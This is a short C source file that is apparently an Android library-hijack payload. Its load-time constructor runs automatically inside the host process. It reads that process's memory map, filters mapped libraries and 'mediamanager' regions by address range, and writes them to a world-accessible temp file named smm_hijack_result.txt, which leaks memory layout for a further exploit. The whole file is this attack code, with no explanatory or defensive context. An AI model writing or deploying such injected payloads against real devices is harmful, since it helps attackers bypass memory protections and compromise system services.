#include <stdio.h>
#include <unistd.h>
#include <string.h>
#define RESULT "/data/local/tmp/smm_hijack_result.txt"
__attribute__((constructor)) void init(void){
    FILE* rf=fopen(RESULT,"w"); if(!rf) return;
    FILE* m=fopen("/proc/self/maps","r"); if(!m){fclose(rf);return;}
    char line[512];
    while(fgets(line,sizeof(line),m)){
        unsigned lo=0; sscanf(line,"%x",&lo);
        /* only r-xp or r--p/rw for 0x80xxxxxx / 0xaaxx / 0x85xx ranges */
        if((lo>>24)==0x80 || (lo>>24)==0x81 || (lo>>24)==0xaa || (lo>>24)==0x85 || (lo>>24)==0xb1 || (lo>>24)==0xb2){
            if(strstr(line,".so")||strstr(line,"mediamanager")){
                fputs(line,rf);
            }
        }
    }
    fclose(m); fclose(rf);
}
